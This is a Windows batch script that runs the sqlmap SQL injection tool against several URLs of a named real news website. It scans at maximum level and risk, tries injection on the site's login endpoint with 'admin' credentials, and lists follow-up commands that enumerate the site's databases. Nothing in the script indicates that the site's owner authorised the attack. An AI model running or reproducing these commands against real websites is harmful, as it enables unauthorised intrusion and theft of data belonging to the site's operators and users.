@echo off
echo 🚀 Starting SQL Injection Testing with SQLmap
echo.


echo.
echo 🔍 Step 2: Testing basic SQL injection...
echo Target: https://freshnewsasia.com/api/user?id=1
echo Command: py tools/sqlmap/sqlmap.py -u "https://freshnewsasia.com/api/user?id=1" --batch
echo.

py tools/sqlmap/sqlmap.py -u "https://freshnewsasia.com/api/user?id=1" --batch --level=5 --risk=3
py tools/sqlmap/sqlmap.py -u "https://freshnewsasia.com/localnews/396348-2025-07-27-23-53-52" --batch --level=5 --risk=3
py tools/sqlmap/sqlmap.py -u "https://en.freshnewsasia.com/index.php" --batch --level=5 --risk=3

echo.
echo 🎯 Step 3: Testing POST parameter injection...
echo Target: https://freshnewsasia.com/api/login
echo.

py tools/sqlmap/sqlmap.py -u "https://freshnewsasia.com/api/login" --data="username=admin&password=test" --batch

echo.
echo 🏁 SQLmap testing completed!
echo.
echo 💡 To run more tests manually:
echo py tools/sqlmap/sqlmap.py -u "https://freshnewsasia.com/api/search?q=test" --batch
echo py tools/sqlmap/sqlmap.py -u "https://freshnewsasia.com/api/product?id=1" --technique=U --batch
echo py tools/sqlmap/sqlmap.py -u "https://freshnewsasia.com/api/user?id=1" --dbs --batch
echo.
pause